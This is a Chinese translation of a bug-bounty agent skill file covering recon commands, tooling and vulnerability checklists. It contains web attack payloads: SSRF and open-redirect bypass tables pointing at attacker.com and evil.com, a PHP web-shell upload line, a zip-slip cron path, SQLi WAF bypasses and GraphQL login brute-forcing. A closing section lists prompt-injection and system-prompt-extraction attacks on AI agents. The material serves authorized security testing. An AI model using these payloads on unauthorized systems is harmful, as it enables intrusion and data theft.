---
name: bb-local-toolkit
description: "Use the full bug bounty workflow when you also need the local path of a tool, wordlist, or clone (SecLists, jhaddix, ffuf, dalfox, ghauri, trufflehog). Covers recon, pre-hunt research, source code audit, web and API vulnerability testing (IDOR, SSRF, XSS, SQLi, OAuth), LLM security testing, bug chaining, finding validation, and reporting. For general workflow routing without local tooling, use bug-bounty. 中文触发词：漏洞赏金、安全测试、渗透测试、漏洞挖掘、信息收集、子域名枚举、XSS测试、SQL注入、SSRF、安全审计、漏洞报告"
sources: community, operator_experience
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/bb-local-toolkit/SKILL.md](../../../../skills/bb-local-toolkit/SKILL.md)

# 漏洞赏金主工作流

完整流程：侦察 -> 学习 -> 挖掘 -> 验证 -> 报告。一个技能覆盖所有环节。

## 唯一重要的问题

> **“攻击者能否此刻针对一名没有做出任何异常行为的真实用户做到这件事，并且造成真实危害（资金被盗、PII 泄露、账户接管、代码执行）？”**
>
> 如果答案是“否” -- **停下。不要写报告。不要再继续探索。放弃这个方向。**

### 理论上的漏洞 = 浪费时间。立即淘汰这些：

| 模式 | 淘汰理由 |
|---|---|
| “理论上可能允许……” | 不可利用 = 不是漏洞 |
| “具备 X、Y、Z 条件的攻击者可以……” | 前置条件过多 |
| “实现有误但无实际影响” | 有错但无害 = 不是漏洞 |
| 含漏洞的死代码 | 不可达 = 不是漏洞 |
| 不含密钥的 source map | 无影响 |
| 仅 DNS 回调的 SSRF | 需要数据外泄或内网访问 |
| 单纯的开放重定向 | 需要 ATO 或 OAuth 利用链 |
| “如果……就可以用于利用链” | 先构建出利用链，然后再报告 |

**你必须证明实际危害。“可能”不是漏洞。证明它能生效，否则就放弃。**

---

## 关键规则

1. **先完整阅读范围** -- 核实每个资产/域名都属于目标组织
2. **不要理论上的漏洞** -- “攻击者能否此刻盗取资金、泄露 PII、接管账户或执行代码？”若不能，停下。
3. **快速淘汰薄弱发现项** -- 写任何报告之前先运行 7-Question Gate
4. **先验证再写报告** -- 先检查 CHANGELOG、设计文档、部署脚本
5. **一次只挖一个漏洞类别** -- 深入挖掘，不要广撒网
6. **确认数据并非本就公开** -- 报告 API “泄露”前先用无痕模式查看 Web UI
7. **5 分钟规则** -- 如果目标探测 5 分钟后毫无发现（全是 401/403/404），换个目标
8. **影响优先挖掘** -- 问“如果鉴权失效，最坏能发生什么？”若无有价值的东西，跳过该目标
9. **凭据泄露需要利用证明** -- 找到密钥还不够，必须证明它们能访问什么
10. **停止浅层侦察的无底洞** -- 不要探测 403，不要 grep 分析统计密钥，不要检查毫无结果的 staging 域名
11. **业务影响重于漏洞类别** -- 严重性取决于上下文，而不只是漏洞类型
12. **深入理解目标** -- 挖掘之前，像真实用户一样了解这个应用
13. **不要过度依赖自动化** -- 自动扫描会撞上 WAF、触发速率限制，找到的也是别人已经发现的漏洞
14. **挖掘竞争较少的漏洞类别** -- XSS/SSRF/XXE 竞争最激烈。拓展到：缓存投毒、Android/移动端漏洞、业务逻辑、竞态条件、OAuth/OIDC 利用链、CI/CD 流水线攻击
15. **一小时规则** -- 在一个目标上卡了一小时没有进展？切换上下文
16. **双重视角方法** -- 把系统化测试（清单）与异常检测（留意意外行为）结合起来
17. **T 型知识结构** -- 在一个领域钻得深，其他领域铺得广

> **完整挖掘方法论** — 5 阶段非线性工作流、开发者心理框架、会话纪律、按阶段路由工具、Wide/Deep 路线选择 — 见 **`skills/bb-methodology/SKILL.md`**。

---

## A->B 漏洞信号方法（集群挖掘）

**找到漏洞 A 时，系统地在其附近寻找 B 和 C。** 这是漏洞赏金中最强大的方法论之一。单个漏洞有回报，利用链的回报高 3-10 倍。

### 已知的 A->B->C 利用链

| 漏洞 A（信号） | 寻找漏洞 B | 升级到 C |
|----------------|---------------|---------------|
| IDOR（读取） | 同一端点上的 PUT/DELETE | 完全操纵账户数据 |
| SSRF（任意） | 云元数据 169.254.169.254 | IAM 凭据外泄 -> RCE |
| XSS（存储型） | 检查会话 cookie 是否设置 HttpOnly | 会话劫持 -> ATO |
| 开放重定向 | OAuth redirect_uri 接受你的域名 | 授权码窃取 -> ATO |
| S3 存储桶可列目录 | 枚举 JS bundle | grep OAuth client_secret -> OAuth 利用链 |
| 速率限制绕过 | OTP 暴力破解 | 账户接管 |
| GraphQL introspection | 缺少字段级鉴权 | 大规模 PII 外泄 |
| 调试端点 | 泄露的环境变量 | 云凭据 -> 基础设施访问 |
| CORS 反射 origin | 用 credentials: include 测试 | 带凭据的数据窃取 |
| Host 头注入 | 密码重置投毒 | 通过重置链接 ATO |

### 集群挖掘流程（6 步）

```
1. CONFIRM A     Verify bug A is real with an HTTP request
2. MAP SIBLINGS  Find all endpoints in the same controller/module/API group
3. TEST SIBLINGS Apply the same bug pattern to every sibling
4. CHAIN         If sibling has different bug class, try combining A + B
5. QUANTIFY      "Affects N users" / "exposes $X value" / "N records"
6. REPORT        One report per chain (not per bug). Chains pay more.
```

### 真实案例

**Coinbase S3->Bundle->Secret->OAuth 利用链：**
```
A: S3 bucket publicly listable (Low alone)
B: JS bundles contain OAuth client credentials
C: OAuth flow missing PKCE enforcement
Result: Full auth code interception chain
```

**Vienna Chatbot 利用链：**
```
A: Debug parameter active in production (Info alone)
B: Chatbot renders HTML in response (dangerouslySetInnerHTML)
C: Stored XSS via bot response visible to other users
Result: P2 finding with real impact
```

---

# 顶尖 1% 黑客思维

## 顶尖黑客的思维方式有何不同

**普通漏洞挖掘者**：跑工具、照着清单检查、30 分钟后放弃。
**顶尖 1%**：建立应用内部机制的心智模型。会问“它为什么这样运作？”，不问“这个端点做什么？”，而问“是什么样的业务决策让开发者这样实现，他们可能走了什么捷径？”

## 挖掘前思维框架

### 第 1 步：核心资产思维
在动手之前先问：“如果我是攻击者，只能对这个应用做一件事，做什么造成的损害最大？”
- 金融应用 -> 掏空资金，转入攻击者账户
- 医疗健康 -> PII 泄露，HIPAA 违规
- SaaS -> 租户数据越界、管理员账户接管
- 认证提供方 -> 整条 SSO 链沦陷

### 第 2 步：开发者共情
站在实现该功能的开发者的角度思考：
- 最简单的实现方式是什么？
- 一个凌晨两点疲惫的开发者会走什么捷径？
- 鉴权在哪里检查 -- 控制器？中间件？数据库层？
- 不先经过端点 A 直接调用端点 B 会发生什么？

### 第 3 步：信任边界映射
```
Client -> CDN -> Load Balancer -> App Server -> Database
         ^               ^              ^
    Where does app STOP trusting input?
    Where does it ASSUME input is already validated?
```

### 第 4 步：功能交互思维
- 这个新功能复用旧鉴权，还是有自己独立的鉴权？
- 移动端 API 与 Web 应用是否共享鉴权逻辑？
- 这个功能是同一团队开发的，还是第三方开发的？

## 顶尖 1% 心智清单
- [ ] 我了解应用的核心商业模式
- [ ] 我已作为真实用户使用该应用 15 分钟以上
- [ ] 我了解技术栈（语言、框架、认证系统、缓存）
- [ ] 我至少读过 3 篇该项目的已公开披露报告
- [ ] 我准备好了 2 个测试账户（攻击者 + 受害者）
- [ ] 我已定义主要目标：今天要挖的一个核心资产

## 顶尖漏洞挖掘者的思维法则

**“挖功能，而不是挖端点”** -- 找出服务于同一功能的所有端点，然后测试它们之间的相互作用。

**“鉴权不一致是你的朋友”** -- 如果应用在 9 处检查鉴权，唯独第 10 处没查，那就是你的漏洞。

**“新上线 == 未经审查”** -- 最近 30 天内上线的功能安全成熟度最低。

**“考虑二阶漏洞”** -- 二阶 SSRF：URL 存入数据库，由 cron 任务抓取。二阶 XSS：存储时干净，在管理面板中渲染时未做安全处理。

**“跟着钱走”** -- 任何涉及支付、账单、额度、退款的功能，都是开发者最常在安全上走捷径的地方。

**“移动应用使用的 API”** -- 移动应用常常调用更旧/不同的 API 版本。同一家公司，不同的攻击面，成熟度更低。

**“diff 能找到漏洞”** -- 对比旧版 API 文档与新版。对比移动端 API 与 Web API。对比免费用户能请求什么、付费用户在响应里得到什么。

---

# 工具

## Go 二进制工具
| 工具 | 用途 |
|------|-----|
| subfinder | 被动子域名枚举 |
| httpx | 探测存活主机 |
| dnsx | DNS 解析 |
| nuclei | 模板扫描器 |
| katana | 爬取 |
| waybackurls | 归档 URL |
| gau | 已知 URL |
| dalfox | XSS 扫描器 |
| ffuf | 模糊测试器 |
| anew | 去重追加 |
| qsreplace | 替换参数值 |
| assetfinder | 子域名枚举 |
| gf | grep 模式（xss、sqli、ssrf、redirect） |
| interactsh-client | OOB 回调 |

## 需要时再安装的工具
| 工具 | 用途 | 安装 |
|------|-----|---------|
| arjun | 隐藏参数发现 | `pip3 install arjun` |
| paramspider | URL 参数挖掘 | `pip3 install paramspider` |
| kiterunner | API 端点爆破 | `go install github.com/assetnote/kiterunner/cmd/kr@latest` |
| cloudenum | 云资产枚举 | `pip3 install cloud_enum` |
| trufflehog | 密钥扫描 | `brew install trufflehog` |
| gitleaks | 密钥扫描 | `brew install gitleaks` |
| XSStrike | 高级 XSS 扫描器 | `pip3 install xsstrike` |
| SecretFinder | JS 密钥提取 | `pip3 install secretfinder` |
| sqlmap | SQL 注入 | `pip3 install sqlmap` |
| subzy | 子域名接管 | `go install github.com/LukaSikic/subzy@latest` |

## 静态分析（Semgrep 快速审计）
```bash
# Install: pip3 install semgrep

# Broad security audit
semgrep --config=p/security-audit ./
semgrep --config=p/owasp-top-ten ./

# Language-specific rulesets
semgrep --config=p/javascript ./src/
semgrep --config=p/python ./
semgrep --config=p/golang ./
semgrep --config=p/php ./
semgrep --config=p/nodejs ./

# Targeted rules
semgrep --config=p/sql-injection ./
semgrep --config=p/jwt ./

# Custom pattern (example: find SQL concat in Python)
semgrep --pattern 'cursor.execute("..." + $X)' --lang python .

# Output to file for analysis
semgrep --config=p/security-audit ./ --json -o semgrep-results.json 2>/dev/null
cat semgrep-results.json | jq '.results[] | select(.extra.severity == "ERROR") | {path:.path, check:.check_id, msg:.extra.message}'
```

## FFUF 高级技巧
```bash
# THE ONE RULE: Always use -ac (auto-calibrate filters noise automatically)
ffuf -w wordlist.txt -u https://target.com/FUZZ -ac

# Authenticated raw request file — IDOR testing (save Burp request to req.txt, replace ID with FUZZ)
seq 1 10000 | ffuf --request req.txt -w - -ac

# Authenticated API endpoint brute
ffuf -u https://TARGET/api/FUZZ -w wordlist.txt -H "Cookie: session=TOKEN" -ac

# Parameter discovery
ffuf -w ~/wordlists/burp-parameter-names.txt -u "https://target.com/api/endpoint?FUZZ=test" -ac -mc 200

# Hidden POST parameters
ffuf -w ~/wordlists/burp-parameter-names.txt -X POST -d "FUZZ=test" -u "https://target.com/api/endpoint" -ac

# Subdomain scan
ffuf -w subs.txt -u https://FUZZ.target.com -ac

# Filter strategies:
# -fc 404,403          Filter status codes
# -fs 1234             Filter by response size
# -fw 50               Filter by word count
# -fr "not found"      Filter regex in response body
# -rate 5 -t 10        Rate limit + fewer threads for stealth
# -e .php,.bak,.old    Add extensions
# -o results.json      Save output
```

## AI 辅助工具
- **strix**（usestrix.com）-- 开源 AI 扫描器，用于自动化初步扫描

---

# 阶段 1：侦察

## 标准侦察流水线
```bash
# Step 1: Subdomains
subfinder -d TARGET -silent | anew /tmp/subs.txt
assetfinder --subs-only TARGET | anew /tmp/subs.txt

# Step 2: Resolve + live hosts
cat /tmp/subs.txt | dnsx -silent | httpx -silent -status-code -title -tech-detect -o /tmp/live.txt

# Step 3: URL collection
cat /tmp/live.txt | awk '{print $1}' | katana -d 3 -silent | anew /tmp/urls.txt
echo TARGET | waybackurls | anew /tmp/urls.txt
gau TARGET | anew /tmp/urls.txt

# Step 4: Nuclei scan
nuclei -l /tmp/live.txt -severity critical,high,medium -silent -o /tmp/nuclei.txt

# Step 5: JS secrets
cat /tmp/urls.txt | grep "\.js$" | sort -u > /tmp/jsfiles.txt
# Run SecretFinder on each JS file

# Step 6: GitHub dorking (if target has public repos)
# GitDorker -org TARGET_ORG -d dorks/alldorksv3
```

## 云资产枚举
```bash
# Manual S3 brute
for suffix in dev staging test backup api data assets static cdn; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://${TARGET}-${suffix}.s3.amazonaws.com/")
  [ "$code" != "404" ] && echo "$code ${TARGET}-${suffix}.s3.amazonaws.com"
done
```

## API 端点发现
```bash
# ffuf API endpoint brute
ffuf -u https://TARGET/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -mc 200,201,301,302,403 -ac
```

## HackerOne 范围获取
```bash
curl -s "https://hackerone.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"query { team(handle: \"PROGRAM_HANDLE\") { name url policy_scopes(archived: false) { edges { node { asset_type asset_identifier eligible_for_bounty instruction } } } } }"}' \
  | jq '.data.team.policy_scopes.edges[].node'
```

## 快速见效清单
- [ ] 子域名接管（`subjack`、`subzy`）
- [ ] 暴露的 `.git`（`/.git/config`）
- [ ] 暴露的环境文件（`/.env`、`/.env.local`）
- [ ] 管理面板的默认凭据
- [ ] JS 密钥（SecretFinder、jsluice）
- [ ] 开放重定向（`?redirect=`、`?next=`、`?url=`）
- [ ] CORS 配置错误（测试 `Origin: https://evil.com` + 凭据）
- [ ] S3/云存储桶
- [ ] GraphQL introspection 开启
- [ ] Spring actuators（`/actuator/env`、`/actuator/heapdump`）
- [ ] Firebase 开放读取（`https://TARGET.firebaseio.com/.json`）

## 技术指纹识别

| 信号 | 技术 |
|---|---|
| Cookie：`XSRF-TOKEN` + `*_session` | Laravel |
| Cookie：`PHPSESSID` | PHP |
| 响应头：`X-Powered-By: Express` | Node.js/Express |
| 响应：`wp-json`/`wp-content` | WordPress |
| 响应：`{"errors":[{"message":` | GraphQL |
| 响应头：`X-Powered-By: Next.js` | Next.js |

## 框架快速见效点

**Laravel**：`/horizon`、`/telescope`、`/.env`、`/storage/logs/laravel.log`
**WordPress**：`/wp-json/wp/v2/users`、`/xmlrpc.php`、`/?author=1`
**Node.js**：`/.env`、`/graphql`（introspection）、`/_debug`
**AWS Cognito**：`/oauth2/userInfo`（泄露 Pool ID）、CORS 反射任意 origin

## 源代码侦察
```bash
# Security surface
cat SECURITY.md 2>/dev/null; cat CHANGELOG.md | head -100 | grep -i "security\|fix\|CVE"
git log --oneline --all --grep="security\|CVE\|fix\|vuln" | head -20

# Dev breadcrumbs
grep -rn "TODO\|FIXME\|HACK\|UNSAFE" --include="*.ts" --include="*.js" | grep -iv "test\|spec"

# Dangerous patterns (JS/TS)
grep -rn "eval(\|innerHTML\|dangerouslySetInner\|execSync" --include="*.ts" --include="*.js" | grep -v node_modules
grep -rn "===.*token\|===.*secret\|===.*hash" --include="*.ts" --include="*.js"
grep -rn "fetch(\|axios\." --include="*.ts" | grep "req\.\|params\.\|query\."

# Dangerous patterns (Solidity)
grep -rn "tx\.origin\|delegatecall\|selfdestruct\|block\.timestamp" --include="*.sol"
```

### 各语言的 grep 模式

```bash
# JavaScript/TypeScript -- prototype pollution, postMessage, RCE sinks
grep -rn "__proto__\|constructor\[" --include="*.js" --include="*.ts" | grep -v node_modules
grep -rn "postMessage\|addEventListener.*message" --include="*.js" | grep -v node_modules
grep -rn "child_process\|execSync\|spawn(" --include="*.js" | grep -v node_modules

# Python -- pickle, yaml.load, eval, shell injection
grep -rn "pickle\.loads\|yaml\.load\|eval(" --include="*.py" | grep -v test
grep -rn "subprocess\|os\.system\|os\.popen" --include="*.py" | grep -v test
grep -rn "__import__\|exec(" --include="*.py"

# PHP -- type juggling, unserialize, LFI
grep -rn "unserialize\|eval(\|preg_replace.*e" --include="*.php"
grep -rn "==.*password\|==.*token\|==.*hash" --include="*.php"
grep -rn "\$_GET\|\$_POST\|\$_REQUEST" --include="*.php" | grep "include\|require\|file_get"

# Go -- template.HTML, race conditions
grep -rn "template\.HTML\|template\.JS\|template\.URL" --include="*.go"
grep -rn "go func\|sync\.Mutex\|atomic\." --include="*.go"

# Ruby -- YAML.load, mass assignment
grep -rn "YAML\.load[^_]\|Marshal\.load\|eval(" --include="*.rb"
grep -rn "attr_accessible\|permit(" --include="*.rb"

# Rust -- panic on network input, unsafe blocks
grep -rn "\.unwrap()\|\.expect(" --include="*.rs" | grep -v "test\|encode\|to_bytes\|serialize"
grep -rn "unsafe {" --include="*.rs" -B5 | grep "read\|recv\|parse\|decode"
grep -rn "as u8\|as u16\|as u32\|as usize" --include="*.rs" | grep -v "checked\|saturating\|wrapping"
```

---

# 阶段 2：学习（挖掘前情报）

## 阅读已公开披露报告
```bash
# By program on HackerOne
curl -s "https://hackerone.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ hacktivity_items(first:25, order_by:{field:popular, direction:DESC}, where:{team:{handle:{_eq:\"PROGRAM\"}}}) { nodes { ... on HacktivityDocument { report { title severity_rating } } } } }"}' \
  | jq '.data.hacktivity_items.nodes[].report'
```

## “改了什么”方法
1. 找到相似技术的已公开披露报告
2. 获取修复提交
3. 阅读 diff -- 识别反模式
4. 在目标中 grep 同样的反模式

## 威胁模型模板
```
TARGET: _______________
CROWN JEWELS: 1.___ 2.___ 3.___
ATTACK SURFACE:
  [ ] Unauthenticated: login, register, password reset, public APIs
  [ ] Authenticated: all user-facing endpoints, file uploads, API calls
  [ ] Cross-tenant: org/team/workspace ID parameters
  [ ] Admin: /admin, /internal, /debug
HIGHEST PRIORITY (crown jewel x easiest entry):
  1.___ 2.___ 3.___
```

## 顶尖报告中的 6 个关键模式
1. **功能复杂度 = 漏洞面** -- 导入、集成、多租户、多步骤工作流
2. **开发者的不一致 = 最强证据** -- 一处用 `timingSafeEqual`，别处用 `===`
3. **“else 分支”漏洞** -- 代理/网关在 else 路径中未做校验就传递原始 token
4. **导入/导出 = SSRF** -- 历史上每个“从 URL 导入”功能都出现过 SSRF
5. **次要/遗留端点 = 无鉴权** -- `/api/v1/` 有防护，但 `/api/` 没有
6. **金融操作中的竞态窗口** -- 检查与扣减是两个独立的数据库操作 = 重复消费

---

# 阶段 3：挖掘

## 笔记系统（没有它就不要开始挖掘）
```markdown
# TARGET: company.com -- SESSION 1

## Interesting Leads (not confirmed bugs yet)
- [14:22] /api/v2/invoices/{id} -- no auth check visible in source, testing...

## Dead Ends (don't revisit)
- /admin -> IP restricted, confirmed by trying 15+ bypass headers

## Anomalies
- GET /api/export returns 200 even when session cookie is missing
- Response time: POST /api/check-user -> 150ms (exists) vs 8ms (doesn't)

## Rabbit Holes (time-boxed, max 15 min each)
- [ ] 10 min: JWT kid injection on auth endpoint

## Confirmed Bugs
- [15:10] IDOR on /api/invoices/{id} -- read+write
```

## 子域名类型 -> 挖掘策略
- **dev/staging/test**：调试端点、关闭的鉴权、详细的报错
- **admin/internal**：默认凭据、IP 绕过请求头（`X-Forwarded-For: 127.0.0.1`）
- **api/api-v2**：用 kiterunner 枚举，检查更旧且未受保护的版本
- **auth/sso**：OAuth 配置错误、`redirect_uri` 中的开放重定向
- **upload/cdn**：CORS、路径遍历、存储型 XSS

## 以 CVE 为种子的审计方法
1. **构建 CVE 评估集** -- 收集目标代码库过往的 5-10 个 CVE
2. **复现旧漏洞** -- 确认你能在旧代码中找到该模式
3. **向前模式匹配** -- 在当前代码中搜索同样的反模式
4. **聚焦宽攻击面** -- JS 引擎、解析器，任何处理不可信外部输入的部分

## Rust/区块链源代码（来之不易的经验）

**panic 路径：编码 vs 解码** -- 编码路径上的 `.unwrap()` 不可由攻击者触发。只有对网络输入进行反序列化/解码时的 panic 才可利用。

**“已知 TODO”不是缓解措施** -- 像 `// Votes are not signed for now` 这样的注释并不意味着安全。

**从已确认的发现项出发进行模式挖掘** -- 如果 `verify_signed_vote` 有问题，检查 `verify_signed_proposal` 和 `verify_commit_signature`。

```bash
# Rust dangerous patterns (network-facing)
grep -rn "\.unwrap()\|\.expect(" --include="*.rs" | grep -v "test\|encode\|to_bytes\|serialize"
grep -rn "if let Ok\|let _ =" --include="*.rs" | grep -i "verify\|sign\|cert\|auth"
grep -rn "TODO\|FIXME\|not signed\|not verified\|for now" --include="*.rs" | grep -i "sign\|verify\|cert\|auth"
```

---

# 漏洞挖掘清单

## IDOR -- 不安全的直接对象引用

> #1 付费最多的 web2 漏洞类别 -- 占所有获得付款提交的 30%。

### IDOR 变体（10 种测试方式）

| 变体 | 测试内容 |
|---------|-------------|
| V1：直接 | 修改 URL 路径中的对象 ID `/api/users/123` -> `/api/users/456` |
| V2：请求体参数 | 修改 POST/PUT JSON 请求体中的 ID `{"user_id": 456}` |
| V3：GraphQL 节点 | `{ node(id: "base64(OtherType:123)") { ... } }` |
| V4：批量 | `/api/users?ids=1,2,3,4,5` -- 一次请求多个 ID |
| V5：嵌套 | 修改父级 ID：`/orgs/{org_id}/users/{user_id}` |
| V6：文件路径 | `/files/download?path=../other-user/file.pdf` |
| V7：可预测 | 连续整数、时间戳、短 UUID |
| V8：方法替换 | GET 返回 403？在同一端点尝试 PUT/PATCH/DELETE |
| V9：版本回退 | v2 被拦截？尝试同一端点的 `/api/v1/` |
| V10：请求头注入 | `X-User-ID: victim_id`, `X-Org-ID: victim_org` |

### IDOR 测试清单
- [ ] 创建两个账户（A = 攻击者，B = 受害者）
- [ ] 以 A 登录，执行所有操作，记录请求中的所有 ID
- [ ] 以 B 登录，用 B 的鉴权重放 A 的请求（携带 A 的 ID）
- [ ] 用交换后的 ID 尝试每个端点 -- 不只是 GET，还有 PUT/DELETE/PATCH
- [ ] 检查 API v1/v2 的差异
- [ ] 检查 GraphQL schema 中是否存在 node() 查询
- [ ] 检查 WebSocket 消息中客户端传入的 ID
- [ ] 测试批量端点（能否一次请求多个 ID？）
- [ ] 尝试添加意料之外的参数：`?user_id=other_user`

### IDOR 利用链（回报更高）
- IDOR + 读取 PII = Medium
- IDOR + 写入（修改他人数据）= High
- IDOR + 管理端点 = Critical（权限提升）
- IDOR + 账户接管路径 = Critical
- IDOR + Chatbot（LLM 读取其他用户数据）= High

## SSRF -- 服务端请求伪造

- [ ] 尝试云元数据：`http://169.254.169.254/latest/meta-data/`
- [ ] 尝试内部服务：`http://127.0.0.1:6379/`（Redis）、`:9200`（Elasticsearch）、`:27017`（MongoDB）
- [ ] 测试所有 IP 绕过技巧（见下表）
- [ ] 测试协议绕过：`file://`、`dict://`、`gopher://`
- [ ] 重点排查：webhook URL、从 URL 导入、头像 URL、PDF 生成器、XML 解析器

### SSRF IP 绕过表（11 种技巧）

| 绕过方式 | Payload | 备注 |
|--------|---------|-------|
| 十进制 IP | `http://2130706433/` | 127.0.0.1 表示为单个十进制数 |
| 十六进制 IP | `http://0x7f000001/` | 十六进制表示 |
| 八进制 IP | `http://0177.0.0.1/` | 八进制 0177 = 127 |
| 短 IP | `http://127.1/` | 缩写形式 |
| IPv6 | `http://[::1]/` | IPv6 回环地址 |
| IPv6 映射 | `http://[::ffff:127.0.0.1]/` | IPv4 映射的 IPv6 |
| 重定向链 | `http://attacker.com/302->http://169.254.169.254` | 检查每一跳 |
| DNS 重绑定 | 注册解析到 127.0.0.1 的域名 | 首次检查 = 外部，抓取时 = 内部 |
| URL 编码 | `http://127.0.0.1%2523@attacker.com` | 解析器混淆 |
| 带圈字母数字 | `http://①②⑦.⓪.⓪.①` | Unicode 数字 |
| 协议走私 | `gopher://127.0.0.1:6379/_INFO` | Redis/其他协议 |

### SSRF 影响链
- 仅 DNS = Informational（不要提交）
- 可访问内部服务 = Medium
- 可读取云元数据 = High（密钥暴露）
- 云元数据 + 外泄密钥 = Critical（云上代码执行）
- 可访问 Docker API = Critical（直接 RCE）

## OAuth / OIDC

- [ ] 缺少 `state` 参数 -> CSRF
- [ ] `redirect_uri` 接受通配符 -> ATO
- [ ] 缺少 PKCE -> 授权码窃取
- [ ] 隐式流程（Implicit flow）-> token 通过 referrer 泄露
- [ ] 认证后重定向中的开放重定向 -> OAuth token 窃取链

### 开放重定向绕过表（11 种技巧）

将开放重定向用于 OAuth 授权码窃取链时使用以下技巧：

| 绕过方式 | Payload | 备注 |
|--------|---------|-------|
| 双重 URL 编码 | `%252F%252F` | 双重解码后变为 `//` |
| 反斜杠 | `https://target.com\@evil.com` | 某些解析器把 `\` 规范化为 `/` |
| 缺少协议 | `//evil.com` | 协议相对 |
| @ 技巧 | `https://target.com@evil.com` | target.com 变成用户名 |
| 协议相对 | `///evil.com` | 三重斜杠 |
| 制表符/换行注入 | `//evil%09.com` | 主机名中的空白字符 |
| 片段技巧 | `https://evil.com#target.com` | 片段误导校验 |
| 空字节 | `https://evil.com%00target.com` | 某些解析器在空字节处截断 |
| 参数污染 | `?next=target.com&next=evil.com` | 后一个值生效 |
| 路径混淆 | `/redirect/..%2F..%2Fevil.com` | 重定向中的路径遍历 |
| Unicode 规范化 | `https://evil.com/target.com` | 视觉混淆 |

## 文件上传

### 文件上传绕过表

| 绕过方式 | 技巧 |
|--------|-----------|
| 双扩展名 | `file.php.jpg`, `file.php%00.jpg` |
| 大小写变化 | `file.pHp`, `file.PHP5` |
| 备用扩展名 | `.phtml`, `.phar`, `.shtml`, `.inc` |
| Content-Type 伪造 | 带 PHP 内容的 `image/jpeg` 请求头 |
| 魔术字节 | `GIF89a; <?php system($_GET['c']); ?>` |
| .htaccess 上传 | `AddType application/x-httpd-php .jpg` |
| SVG XSS | `<svg onload=alert(1)>` |
| 竞态条件 | 上传后趁清理运行前执行 |
| JPEG/PHP 多态文件 | 既是合法 JPEG 又是合法 PHP |
| Zip slip | 归档内文件名包含 `../../etc/cron.d/shell` |

### 魔术字节参考
| 类型 | Hex |
|------|-----|
| JPEG | `FF D8 FF` |
| PNG | `89 50 4E 47 0D 0A 1A 0A` |
| GIF | `47 49 46 38` |
| PDF | `25 50 44 46` |
| ZIP/DOCX/XLSX | `50 4B 03 04` |

## 竞态条件

- [ ] 优惠码 / 促销码
- [ ] 礼品卡兑换
- [ ] 资金转账 / 提现
- [ ] 投票 / 评分限制
- [ ] 通过竞态暴力破解 OTP 验证

```bash
seq 20 | xargs -P 20 -I {} curl -s -X POST https://TARGET/redeem \
  -H "Authorization: Bearer $TOKEN" -d 'code=PROMO10' &
wait
```

### Turbo Intruder -- 单包攻击（所有请求同时到达）
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=1,
                           pipeline=False,
                           engine=Engine.BURP2)
    for i in range(20):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')  # all 20 fire in a single TCP packet

def handleResponse(req, interesting):
    table.add(req)
```

## 业务逻辑
- [ ] 购物车中的负数数量
- [ ] 价格参数篡改
- [ ] 跳过工作流（例如不结账直接支付）
- [ ] 通过注册字段提升角色
- [ ] 降级后权限残留

## XSS -- 跨站脚本

### XSS 危险输出点（grep 这些）
```javascript
// HIGH RISK
innerHTML = userInput
outerHTML = userInput
document.write(userInput)
eval(userInput)
setTimeout(userInput, ...)    // string form
setInterval(userInput, ...)
new Function(userInput)

// MEDIUM RISK (context-dependent)
element.src = userInput        // JavaScript URI possible
element.href = userInput
location.href = userInput
```

### XSS 利用链（从 Medium 升级到 High/Critical）
- XSS + 敏感页面（银行、管理后台）= High
- XSS + 窃取 CSRF token = 绕过 CSRF -> 关键操作
- XSS + service worker = 跨页面持久 XSS
- XSS + 通过伪造登录表单窃取凭据 = ATO
- chatbot 响应中的 XSS = 存储型 XSS 利用链

## SQL 注入

### 检测
```bash
# Single quote test
' OR '1'='1
' OR 1=1--
' UNION SELECT NULL--

# Error-based detection
'; SELECT 1/0--    # divide by zero error reveals SQLi
```

### 现代 SQLi WAF 绕过
```sql
-- Comment variation
/*!50000 SELECT*/ * FROM users
SE/**/LECT * FROM users
-- Case variation
SeLeCt * FrOm uSeRs
-- URL encoding
%27 OR %271%27=%271
-- Unicode apostrophe
' OR '1'='1
```

## GraphQL

### Introspection（单独 = Informational，但会暴露攻击面）
```graphql
{ __schema { types { name fields { name type { name } } } } }
```

### 缺少字段级鉴权
```graphql
# User query returns only own data
{ user(id: 1) { name email } }
# But node() bypasses per-object auth:
{ node(id: "dXNlcjoy") { ... on User { email phoneNumber ssn } } }
```

### 批量攻击（绕过速率限制）
```json
[
  {"query": "{ login(email: \"user@test.com\", password: \"pass1\") }"},
  {"query": "{ login(email: \"user@test.com\", password: \"pass2\") }"},
  "...100 more..."
]
```

## LLM / AI 功能

- [ ] 通过传入 LLM 的用户输入进行提示注入
- [ ] 通过 AI 处理的文档/URL 进行间接注入
- [ ] 聊天记录中的 IDOR（枚举会话 ID）
- [ ] 通过角色扮演/编码提取系统提示词
- [ ] 通过滥用代码执行工具实现 RCE
- [ ] ASCII 走私（LLM 输出中的不可见 Unicode）

### 智能体 AI 挖掘（OWASP ASI01-ASI10）

当目标拥有可访问工具的 AI 智能体时，以下是 10 类攻击面：

| ID | 漏洞类别 | 测试内容 |
|----|-----------|-------------|
| ASI01 | 提示注入 | 通过用户输入覆盖系统提示词 -- 让智能体忽略自身规则 |
| ASI02 | 工具滥用 | 让 AI 用攻击者控制的参数调用工具（通过“fetch URL”实现 SSRF，通过代码工具实现 RCE） |
| ASI03 | 数据外泄 | 通过精心构造的提示词泄露上下文，提取训练数据 / PII |
| ASI04 | 权限提升 | 利用 AI 访问仅管理员可用的工具 -- 智能体的权限比用户更宽 |
| ASI05 | 间接注入 | 投毒 AI 处理的文档/URL -- 抓取内容中的隐藏指令 |
| ASI06 | 过度自主 | AI 未经确认就执行破坏性操作 -- 删除、发送、支付 |
| ASI07 | 模型 DoS | 构造导致无限循环、过度 token 消耗或 OOM 的输入 |
| ASI08 | 不安全输出 | AI 生成的输出被渲染，产生 XSS/SQLi/命令注入 |
| ASI09 | 供应链 | AI 调用的插件/工具/MCP 服务器被攻陷 |
| ASI10 | 敏感信息泄露 | AI 泄露内部配置、API 密钥、系统提示词、用户数据 |

**研判规则：** 单独 ASI = Informational。必须串联到 IDOR/外泄/RCE/ATO 才能拿到付费赏金。

